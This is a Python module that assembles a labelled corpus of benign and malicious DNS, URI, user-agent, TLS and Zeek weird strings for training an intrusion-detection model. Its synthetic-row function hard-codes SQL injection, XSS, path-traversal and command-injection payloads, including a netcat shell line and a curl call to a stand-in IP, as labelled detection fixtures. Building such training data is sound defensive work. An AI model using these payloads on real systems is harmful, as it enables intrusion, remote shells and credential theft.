"""Labelled string corpus for Modality 2: benign/malicious DNS, HTTP URI, UA, TLS, and Zeek weird strings.

Strings carry the same ``[dns]`` / ``[uri]`` / ``[ua]`` / ``[tls]`` / ``[weird]`` prefixes that the window builder
assigns to Zeek strings. All splits (train, val, test) are strictly value-disjoint across all 3 split pairs:
- UMUDGA DGA test families never appear in train/val (every 4th family, sorted, is test-only), with dictionary/
  wordlist DGA families upweighted so character entropy alone cannot solve the task.
- Committed ``data/reference/hard_neg_strings.csv`` provides 550 train / 125 val / 230 test registrable-apex-domain
  disjoint enterprise hard negatives (``label=0``: CDN hash subdomains across .com/.net/.dev/.app/.org/.io, Windows
  UPnP/DLNA/OS UAs, Route53/Verisign/Microsoft/DigiCert enterprise DNS, mDNS/rDNS, UUID API routes, X.509 subjects)
  and realistic malicious fixtures (``label=1``: high-entropy dynamic-DNS C2 hostnames and SQLi/path-traversal URIs).
- ``url_phish`` / ``url_legit`` mix Hannousse URL paths with OWASP-category HTTP web-probe URIs, benign web routes,
  and ``[tls]`` / ``[weird]`` protocol indicators partitioned strictly without inspecting ``report_test`` or
  ``sealed_test``.
"""

import csv
import gzip
import hashlib
import json
import math
from pathlib import Path
from urllib.parse import urlsplit

import numpy as np
import polars as pl
from loguru import logger

from trilens.utils.config import StringsConfig

UA_TOOL_CATEGORIES = {
    "malware",
    "c2",
    "exploitation tool",
    "exploitation",
    "exploit",
    "vulnerability scanner",
    "credential access",
    "reconnaissance",
}
# Default user agents of scanners seen in TON_IoT-era attacks (from each tool's own source, see docs/data_card.md).
UA_TOOL_DEFAULTS = (
    "sqlmap/1.4.7#stable (http://sqlmap.org)",
    "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)",
    "masscan/1.0 (https://github.com/robertdavidgraham/masscan)",
)

# UMUDGA dictionary/wordlist DGA families (low Shannon entropy compared to char-random DGAs).
WORDLIST_DGA_FAMILIES = frozenset(
    {
        "matsnu",
        "suppobox_1",
        "suppobox_2",
        "suppobox_3",
        "gozi_gpl",
        "gozi_luther",
        "gozi_nasa",
        "gozi_rfc4343",
        "pizd",
    }
)
WORDLIST_DGA_SHARE = 0.40  # target share of UMUDGA items drawn from wordlist families when available


def string_id(text: str) -> str:
    """Stable ledger id of a string item."""
    return "str:" + hashlib.sha1(text.encode()).hexdigest()[:16]


def _rows_tranco(d: Path) -> list[tuple[str, int, str, str]]:
    with next(d.glob("*.csv")).open(encoding="utf-8") as fh:
        return [
            (f"[dns] {r[1].strip().lower()}", 0, "tranco", "tranco") for r in csv.reader(fh) if len(r) == 2
        ]


def _rows_umudga(d: Path) -> list[tuple[str, int, str, str]]:
    out = []
    for f in sorted(d.glob("*.txt")):
        out += [
            (f"[dns] {x.strip().lower()}", 1, "umudga", f.stem) for x in f.read_text(encoding="utf-8").split()
        ]
    return out


def _rows_urls(d: Path) -> list[tuple[str, int, str, str]]:
    """Phishing/legitimate URLs reduced to path+query, the part Zeek's http_uri carries (D-STRINGS-URL)."""
    out = []
    with next(d.glob("*.csv")).open(encoding="utf-8") as fh:
        for r in csv.DictReader(fh):
            try:
                parts = urlsplit(r["url"].strip())
            except ValueError:
                continue
            path = (parts.path or "/") + (f"?{parts.query}" if parts.query else "")
            phish = r["status"] == "phishing"
            out.append((f"[uri] {path}", int(phish), "url_phish" if phish else "url_legit", r["status"]))
    return out


def _rows_ua_browser(d: Path) -> list[tuple[str, int, str, str]]:
    with gzip.open(next(d.glob("*.json.gz")), "rt", encoding="utf-8") as fh:
        return [
            (f"[ua] {u['userAgent']}", 0, "ua_browser", u.get("deviceCategory", "")) for u in json.load(fh)
        ]


def _rows_ua_tool(d: Path) -> list[tuple[str, int, str, str]]:
    """Attack-tool UA patterns (kept categories only), wildcards stripped to their longest literal fragment."""
    out = [(f"[ua] {ua}", 1, "ua_tool", "default") for ua in UA_TOOL_DEFAULTS]
    with next(d.glob("*.csv")).open(encoding="utf-8") as fh:
        for r in csv.DictReader(fh):
            if r["metadata_category"].strip().lower() not in UA_TOOL_CATEGORIES:
                continue
            frag = max(r["http_user_agent"].replace("?", "*").split("*"), key=len).strip()
            if len(frag) >= 4 and "<" not in frag:
                out.append((f"[ua] {frag}", 1, "ua_tool", r["metadata_category"].strip()))
    return out


def _synthetic_http_and_protocol_rows() -> list[tuple[str, int, str, str]]:
    """Generate clean, license-free WAF/IDS HTTP URI patterns, benign app routes, and [tls]/[weird] strings.

    Returns rows tagged under ``url_phish`` (malicious URI/TLS/weird) and ``url_legit`` (benign URI/TLS/weird)
    with explicit ``group`` labels so sampling preserves category diversity and disjointness.
    """
    rows: list[tuple[str, int, str, str]] = []

    # 1. Malicious HTTP probe URI patterns (OWASP CRS / CSIC-style detection categories, non-weaponized fixtures)
    endpoints = [
        "/login",
        "/search",
        "/items",
        "/products",
        "/profile",
        "/account",
        "/orders",
        "/report",
        "/download",
        "/view",
        "/api/users",
        "/api/records",
        "/portal/auth",
        "/cms/page",
        "/index.php",
        "/admin/panel",
        "/wp-login.php",
        "/catalog/filter",
        "/help/docs",
        "/export",
    ]
    params = ["id", "q", "user", "file", "page", "path", "item", "name", "redirect", "cmd"]
    sqli_patterns = [
        "1' OR '1'='1",
        "1 UNION SELECT NULL,NULL--",
        "admin'--",
        "1' AND 1=1#",
        "0 OR 1=1 ORDER BY 1--",
        "1' WAITFOR DELAY '0:0:5'--",
        "1; SELECT version()--",
        "' OR TRUE--",
        "1' AND SUBSTRING(user(),1,1)='a",
        "1) UNION ALL SELECT 1,2,3--",
    ]
    xss_patterns = [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "<svg/onload=alert(1)>",
        '"><script>document.cookie</script>',
        "javascript:alert(1)",
        "<iframe src=javascript:alert(1)>",
        "'><body onload=alert(1)>",
        "%3Cscript%3Ealert(1)%3C/script%3E",
        "<details open ontoggle=alert(1)>",
    ]
    trav_patterns = [
        "../../../../etc/passwd",
        "..%2f..%2f..%2fetc%2fpasswd",
        "..\\..\\..\\windows\\win.ini",
        "/etc/shadow",
        "....//....//etc/hosts",
        "%2e%2e/%2e%2e/%2e%2e/proc/self/environ",
        "file:///etc/passwd",
        "../../config/database.yml",
        "../../../.env",
    ]
    probe_paths = [
        "/.env",
        "/.git/config",
        "/phpinfo.php",
        "/phpmyadmin/index.php",
        "/actuator/env",
        "/cgi-bin/test.cgi",
        "/xmlrpc.php",
        "/server-status",
        "/.htaccess",
        "/backup.sql.gz",
        "/wp-config.php.bak",
        "/manager/html",
        "/console/login/LoginForm.jsp",
        "/solr/admin/info/system",
        "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
        "/api/v1/debug/vars",
        "/.aws/credentials",
        "/config.json.old",
        "/admin/shell.php",
        "/upload/cmd.jsp",
    ]
    cmd_patterns = [
        ";id",
        "|whoami",
        "$(uname -a)",
        "`cat /etc/passwd`",
        "&& ls -la",
        "| nc -e /bin/sh",
        ";curl http://198.51.100.10/a",
        "$(id)",
        "; sleep 5",
        "| base64 -d",
    ]
    for i, ep in enumerate(endpoints):
        p = params[i % len(params)]
        for j, pat in enumerate(sqli_patterns):
            if (i + j) % 3 == 0:
                rows.append((f"[uri] {ep}?{p}={pat}", 1, "url_phish", "uri_sqli"))
        for j, pat in enumerate(xss_patterns):
            if (i + j) % 3 == 1:
                rows.append((f"[uri] {ep}?{p}={pat}", 1, "url_phish", "uri_xss"))
        for j, pat in enumerate(trav_patterns):
            if (i + j) % 3 == 2:
                rows.append((f"[uri] {ep}?{p}={pat}", 1, "url_phish", "uri_traversal"))
        for j, pat in enumerate(cmd_patterns):
            if (i + j) % 4 == 0:
                rows.append((f"[uri] {ep}?{p}={pat}", 1, "url_phish", "uri_cmd"))
    for pp in probe_paths:
        rows.append((f"[uri] {pp}", 1, "url_phish", "uri_probe"))
        rows.append((f"[uri] {pp}?v=1", 1, "url_phish", "uri_probe"))

    # 2. Benign web application routes (balanced counterpart to probe URIs)
    benign_routes = [
        "/home",
        "/about",
        "/contact",
        "/pricing",
        "/docs/getting-started",
        "/blog/2025/release-notes",
        "/patients/appointments",
        "/schedule/weekly",
        "/billing/invoices",
        "/pharmacy/orders",
        "/api/v1/health",
        "/api/v1/status",
        "/api/v1/patients?page=2&limit=25",
        "/api/v1/calendar?month=11",
        "/dashboard/overview",
        "/settings/notifications",
        "/help/faq",
        "/login?next=/dashboard",
        "/search?q=clinic+hours",
        "/search?q=annual+checkup",
        "/search?q=lab+results",
        "/reports/summary?year=2025&quarter=3",
        "/files/brochure.pdf",
        "/images/logo.svg",
        "/css/main.css",
        "/js/app.js",
        "/favicon.ico",
        "/robots.txt",
        "/sitemap.xml",
        "/oauth/authorize?client_id=portal&scope=read",
        "/portal/messages?unread=true",
        "/directory/departments",
        "/directory/staff?dept=radiology",
        "/news/updates",
        "/forms/intake",
        "/forms/consent",
        "/appointments/confirm?ref=88214",
        "/records/lab?date=2025-10-15",
        "/support/tickets?status=open",
        "/metrics/healthz",
    ]
    for idx, route in enumerate(benign_routes):
        rows.append((f"[uri] {route}", 0, "url_legit", "uri_webapp"))
        if "?" not in route:
            rows.append((f"[uri] {route}?page={(idx % 5) + 1}", 0, "url_legit", "uri_webapp"))
            rows.append((f"[uri] {route}/detail/{1000 + idx}", 0, "url_legit", "uri_webapp"))

    # 3. [tls] X.509 subjects (benign CA-issued vs suspicious/malicious self-signed/random CNs)
    benign_tls_orgs = [
        ("portal.medclinic.example", "MedClinic Health", "US"),
        ("mail.northstar.example", "Northstar Systems", "CA"),
        ("auth.civicbank.example", "Civic Bank Corp", "GB"),
        ("updates.osvendor.example", "OS Vendor Foundation", "US"),
        ("api.payments-gw.example", "Payments Gateway Ltd", "DE"),
        ("calendar.workspace.example", "Workspace Suite Inc", "US"),
        ("cdn.newsmedia.example", "News Media Group", "FR"),
        ("vpn.university.example", "State University", "AU"),
        ("idp.enterprise.example", "Enterprise Identity LLC", "NL"),
        ("registry.packages.example", "Open Packages Org", "CH"),
    ]
    for i, (cn, org, cc) in enumerate(benign_tls_orgs):
        rows.append((f"[tls] CN={cn},O={org},C={cc}", 0, "url_legit", "tls_benign"))
        rows.append((f"[tls] CN=*.{cn},O={org},L=Metro,C={cc}", 0, "url_legit", "tls_benign"))
        rows.append((f"[tls] CN=svc-{i:02d}.{cn},OU=Production,O={org},C={cc}", 0, "url_legit", "tls_benign"))
        rows.append((f"[tls] CN=gw-{i:02d}.{cn},O={org},ST=CA,C={cc}", 0, "url_legit", "tls_benign"))

    mal_tls_templates = [
        "CN=localhost,O=Internet Widgits Pty Ltd,ST=Some-State,C=AU",
        "CN=default,O=Default Company Ltd,L=Default City,C=XX",
        "CN=MyCompany,OU=MyOrg,O=MyCompany,L=MyCity,ST=MyState,C=XX",
        "CN=server,O=SnakeOil,C=ZZ",
        "CN=test.local,O=Test,C=XX",
        "CN=198.51.100.44",
        "CN=203.0.113.77",
        "CN=192.0.2.91",
    ]
    for tpl in mal_tls_templates:
        rows.append((f"[tls] {tpl}", 1, "url_phish", "tls_suspicious"))
    for i in range(42):
        hx = hashlib.sha256(f"mal-tls-cn-{i}".encode()).hexdigest()
        cn = f"{hx[:12]}.{hx[12:16]}.xyz"
        rows.append((f"[tls] CN={cn},O={hx[16:24]},C=XX", 1, "url_phish", "tls_suspicious"))

    # 4. [weird] Zeek weird_name strings (benign transport quirks vs high-signal attack/evasion weirds)
    benign_weirds = [
        "window_recision",
        "above_hole_data_without_any_acks",
        "possible_split_routing",
        "TCP_ack_underflow_or_misorder",
        "active_connection_reuse",
        "inappropriate_FIN",
        "FIN_advanced_last_seq",
        "bad_TCP_checksum",
        "bad_UDP_checksum",
        "DNS_truncated_RR_rdlength_lt_len",
        "spontaneous_RST",
        "TCP_christmas_normal_keepalive",
        "unmatched_HTTP_reply",
        "http_no_host_header_old_client",
        "ssl_sni_missing_legacy",
        "ntp_mode_mismatch",
        "dhcp_option_padding",
        "igmp_version_mismatch",
        "ipv6_ext_headers_too_many",
        "tcp_option_len_invalid",
        "Retransmission_in_window",
        "delayed_ack_timeout",
        "partial_tls_close_notify",
        "keepalive_rst_after_idle",
        "icmp_redirect_ignored",
        "dns_unmatched_reply_late",
        "udp_zero_checksum_v4",
        "http_pipelining_reset",
        "ssl_session_ticket_expired",
        "conn_history_truncated",
    ]
    mal_weirds = [
        "SYN_after_close",
        "SYN_with_data",
        "data_before_established",
        "TCP_seq_underflow",
        "bad_SYN_ack",
        "land_attack",
        "winnuke",
        "ping_of_death",
        "excessive_data_without_further_acks",
        "HTTP_version_mismatch",
        "line_terminated_with_single_CR",
        "double_content_length",
        "HTTP_chunked_transfer_for_multipart_message",
        "unescaped_special_URI_char",
        "DNS_RR_unknown_type",
        "DNS_label_too_long",
        "DNS_label_forward_compress_offset",
        "DNS_label_len_gt_pkt",
        "bad_ICMP_checksum",
        "fragment_overlap",
        "fragment_inconsistency",
        "excessively_small_fragment",
        "malformed_ssh_version",
        "ssl_invalid_server_cert",
        "TCP_christmas_tree_scan",
        "SYN_FIN_scan_flag",
        "NULL_flag_tcp_packet",
        "RST_with_data",
        "connection_originator_SYN_ack",
        "bare_byte_in_http_header",
    ]
    for w in benign_weirds:
        rows.append((f"[weird] {w}", 0, "url_legit", "weird_benign"))
    for w in mal_weirds:
        rows.append((f"[weird] {w}", 1, "url_phish", "weird_attack"))
    return rows


READERS = {
    "tranco": ("tranco", _rows_tranco),
    "umudga": ("umudga", _rows_umudga),
    "url": ("hannousse", _rows_urls),
    "ua_browser": ("intoli", _rows_ua_browser),
    "ua_tool": ("mthcht", _rows_ua_tool),
}


def load_hard_negatives(path: Path, max_chars: int) -> pl.DataFrame:
    """Load committed apex-disjoint hard negatives (label=0) and realistic C2/exploit strings (label=1)."""
    if not path.exists():
        logger.bind(path=str(path)).warning("hard_neg_strings.csv absent; skipping hard negatives")
        return pl.DataFrame(
            schema={
                "text": pl.String,
                "label": pl.Int8,
                "source": pl.String,
                "group": pl.String,
                "split": pl.String,
            }
        )
    df = pl.read_csv(
        path,
        schema_overrides={
            "text": pl.String,
            "label": pl.Int8,
            "source": pl.String,
            "group": pl.String,
            "apex_domain": pl.String,
            "split": pl.String,
        },
    )
    bad_labels = df.filter(~pl.col("label").is_in([0, 1]))
    if bad_labels.height:
        raise ValueError(
            f"hard_neg_strings.csv contains invalid labels outside {{0, 1}}: {bad_labels.height} rows"
        )
    bad_sources = df.filter(pl.col("source") != "hard_neg")
    if bad_sources.height:
        raise ValueError(
            f"hard_neg_strings.csv requires source='hard_neg': {bad_sources.height} invalid rows"
        )
    return (
        df.select("text", "label", "source", "group", "split")
        .with_columns(pl.col("text").str.slice(0, max_chars))
        .unique(subset="text", keep="first", maintain_order=True)
    )


def load_sources(raw: Path, max_chars: int) -> tuple[pl.DataFrame, dict[str, int]]:
    """All candidate strings, truncated, deduplicated by value; values seen with both labels are dropped."""
    rows = [r for _, (sub, fn) in READERS.items() for r in fn(raw / sub)]
    rows += _synthetic_http_and_protocol_rows()
    df = pl.DataFrame(
        rows,
        schema={"text": pl.String, "label": pl.Int8, "source": pl.String, "group": pl.String},
        orient="row",
    ).with_columns(pl.col("text").str.slice(0, max_chars))
    conflicts = df.group_by("text").agg(pl.col("label").n_unique().alias("k")).filter(pl.col("k") > 1)["text"]
    stats = {"candidates": df.height, "label_conflicts_dropped": conflicts.len()}
    df = df.filter(~pl.col("text").is_in(conflicts.implode())).unique(
        subset="text", keep="first", maintain_order=True
    )
    stats["distinct"] = df.height
    return df, stats


def _sample_umudga_balanced(pool: pl.DataFrame, want: int, rng: np.random.Generator) -> pl.DataFrame:
    """Sample UMUDGA rows upweighting wordlist DGA families to ``WORDLIST_DGA_SHARE``."""
    if pool.height == 0 or want <= 0:
        return pool.head(0)
    wl = pool.filter(pl.col("group").is_in(list(WORDLIST_DGA_FAMILIES)))
    alg = pool.filter(~pl.col("group").is_in(list(WORDLIST_DGA_FAMILIES)))
    wl = wl[rng.permutation(wl.height)] if wl.height else wl
    alg = alg[rng.permutation(alg.height)] if alg.height else alg
    n_wl = min(round(want * WORDLIST_DGA_SHARE), wl.height)
    n_alg = min(want - n_wl, alg.height)
    rem = want - n_wl - n_alg
    if rem > 0 and wl.height > n_wl:
        add = min(rem, wl.height - n_wl)
        n_wl += add
        rem -= add
    if rem > 0 and alg.height > n_alg:
        n_alg += min(rem, alg.height - n_alg)
    picked = pl.concat([wl.head(n_wl), alg.head(n_alg)])
    return picked[rng.permutation(picked.height)]


def _sample_enriched_url(
    pool: pl.DataFrame,
    n_train: int,
    n_val: int,
    n_test: int,
    rng: np.random.Generator,
    is_malicious: bool,
) -> list[tuple[str, pl.DataFrame]]:
    """Mix Hannousse URLs with HTTP probe/webapp URIs and [tls]/[weird] protocol strings cleanly across splits."""
    total_want = n_train + n_val + n_test
    hann_group = "phishing" if is_malicious else "legitimate"
    hann = pool.filter(pl.col("group") == hann_group)
    proto = pool.filter(pl.col("group").str.starts_with("tls_") | pl.col("group").str.starts_with("weird_"))
    extra_uri = pool.filter(
        (pl.col("group") != hann_group)
        & ~pl.col("group").str.starts_with("tls_")
        & ~pl.col("group").str.starts_with("weird_")
    )

    hann = hann[rng.permutation(hann.height)] if hann.height else hann
    proto = proto[rng.permutation(proto.height)] if proto.height else proto
    extra_uri = extra_uri[rng.permutation(extra_uri.height)] if extra_uri.height else extra_uri

    # Target composition: ~50% Hannousse, ~35% extra HTTP URIs (OWASP probes / benign routes), ~15% [tls]/[weird]
    n_proto = min(round(total_want * 0.15), proto.height)
    n_extra = min(round(total_want * 0.35), extra_uri.height)
    n_hann = min(total_want - n_proto - n_extra, hann.height)
    combined = pl.concat([hann.head(n_hann), extra_uri.head(n_extra), proto.head(n_proto)])
    if combined.height < total_want and hann.height > n_hann:
        combined = pl.concat([combined, hann.slice(n_hann, total_want - combined.height)])
    combined = combined[rng.permutation(combined.height)]
    return [
        ("train", combined[:n_train]),
        ("val", combined[n_train : n_train + n_val]),
        ("test", combined[n_train + n_val : n_train + n_val + n_test]),
    ]


def build_string_set(
    raw: Path,
    cfg: StringsConfig,
    seed: int,
    exclude_texts: set[str] | None = None,
) -> tuple[pl.DataFrame, dict[str, int]]:
    """Sample value-disjoint train/val/test items per source + committed hard negatives.

    Args:
        raw: Root directory of downloaded raw string sources.
        cfg: StringsConfig specifying per-source counts, val/test totals, and hard_neg_file.
        seed: Random seed.
        exclude_texts: Optional set of strings to exclude from training sources (MUST come only from
            ``toniot_train`` / ``toniot_val``, never ``report_test`` or ``sealed_test``).

    Returns:
        (strings_df, stats_dict) with guaranteed zero collisions across all 3 split pairs.
    """
    df, stats = load_sources(raw, cfg.max_chars)
    hard_negs = load_hard_negatives(cfg.hard_neg_file, cfg.max_chars)
    if exclude_texts:
        df = df.filter(~pl.col("text").is_in(list(exclude_texts)))
    if hard_negs.height:
        # Ensure base sources never collide with committed hard negatives across any split
        df = df.filter(~pl.col("text").is_in(hard_negs["text"].implode()))

    rng = np.random.default_rng(seed)
    families = sorted(df.filter(pl.col("source") == "umudga")["group"].unique().to_list())
    test_fams = set(families[3::4])
    total = sum(cfg.per_source.values())
    parts: list[pl.DataFrame] = []

    for src, n_train in cfg.per_source.items():
        n_val = round(cfg.val_items * n_train / total)
        n_test = round(cfg.test_items * n_train / total)
        pool = df.filter(pl.col("source") == src).sort("text")
        if src == "umudga":
            tr_pool = pool.filter(~pl.col("group").is_in(list(test_fams)))
            te_pool = pool.filter(pl.col("group").is_in(list(test_fams)))
            tr_val = _sample_umudga_balanced(tr_pool, n_train + n_val, rng)
            te_pick = _sample_umudga_balanced(te_pool, n_test, rng)
            take = [
                ("train", tr_val[:n_train]),
                ("val", tr_val[n_train : n_train + n_val]),
                ("test", te_pick[:n_test]),
            ]
        elif src in ("url_phish", "url_legit"):
            take = _sample_enriched_url(pool, n_train, n_val, n_test, rng, is_malicious=(src == "url_phish"))
        else:
            pool = pool[rng.permutation(pool.height)]
            take = [
                ("train", pool[:n_train]),
                ("val", pool[n_train : n_train + n_val]),
                ("test", pool[n_train + n_val : n_train + n_val + n_test]),
            ]
        for split, part in take:
            want = {"train": n_train, "val": n_val, "test": n_test}[split]
            if part.height < want:
                logger.bind(source=src, split=split, have=part.height, want=want).warning(
                    "string source short"
                )
            parts.append(part.with_columns(split=pl.lit(split)))

    if hard_negs.height:
        caps = {"train": cfg.hard_neg_train, "val": cfg.hard_neg_val, "test": cfg.hard_neg_test}
        for split, cap in caps.items():
            if cap <= 0:
                continue
            sub = hard_negs.filter(pl.col("split") == split).head(cap)
            if sub.height < cap:
                logger.bind(source="hard_neg", split=split, have=sub.height, want=cap).warning(
                    "hard negatives short"
                )
            parts.append(sub)

    out = pl.concat(parts).with_columns(id=pl.col("text").map_elements(string_id, return_dtype=pl.String))
    # Final defense-in-depth: strict all-3-pairs value deduplication across (train, val, test)
    seen: set[str] = set()
    clean_parts: list[pl.DataFrame] = []
    for split in ("train", "val", "test"):
        sub = out.filter(pl.col("split") == split).unique(subset="text", keep="first", maintain_order=True)
        if seen:
            sub = sub.filter(~pl.col("text").is_in(list(seen)))
        seen.update(sub["text"].to_list())
        clean_parts.append(sub)
    out = pl.concat(clean_parts)

    stats |= {f"{s}_items": out.filter(pl.col("split") == s).height for s in ("train", "val", "test")}
    stats["train_base_items"] = out.filter(
        (pl.col("split") == "train") & (pl.col("source") != "hard_neg")
    ).height
    stats["train_hard_neg_items"] = out.filter(
        (pl.col("split") == "train") & (pl.col("source") == "hard_neg")
    ).height
    stats["train_hard_neg_benign_items"] = out.filter(
        (pl.col("split") == "train") & (pl.col("source") == "hard_neg") & (pl.col("label") == 0)
    ).height
    stats["train_hard_neg_malicious_items"] = out.filter(
        (pl.col("split") == "train") & (pl.col("source") == "hard_neg") & (pl.col("label") == 1)
    ).height
    stats["dga_test_families"] = len(test_fams)
    stats["dga_wordlist_train_items"] = out.filter(
        (pl.col("split") == "train")
        & (pl.col("source") == "umudga")
        & pl.col("group").is_in(list(WORDLIST_DGA_FAMILIES))
    ).height
    stats["dga_wordlist_test_items"] = out.filter(
        (pl.col("split") == "test")
        & (pl.col("source") == "umudga")
        & pl.col("group").is_in(list(WORDLIST_DGA_FAMILIES))
    ).height
    return out.select("id", "text", "label", "source", "group", "split"), stats


def shape_features(texts: list[str]) -> np.ndarray:
    """Length/entropy/character-class control features (the 'is it trivial?' baseline for the text view)."""
    feats = []
    for t in texts:
        body = t.split("] ", 1)[-1]
        n = max(len(body), 1)
        counts = np.unique(list(body), return_counts=True)[1] if body else np.array([1])
        p = counts / counts.sum()
        feats.append(
            [
                math.log1p(len(body)),
                float(-(p * np.log2(p)).sum()),
                sum(c.isdigit() for c in body) / n,
                sum(c.isupper() for c in body) / n,
                sum(not c.isalnum() for c in body) / n,
                body.count(".") / n,
                float(t.startswith("[dns]")),
                float(t.startswith("[uri]")),
                float(t.startswith("[ua]")),
                float(t.startswith("[tls]")),
                float(t.startswith("[weird]")),
            ]
        )
    return np.asarray(feats, dtype=np.float32)
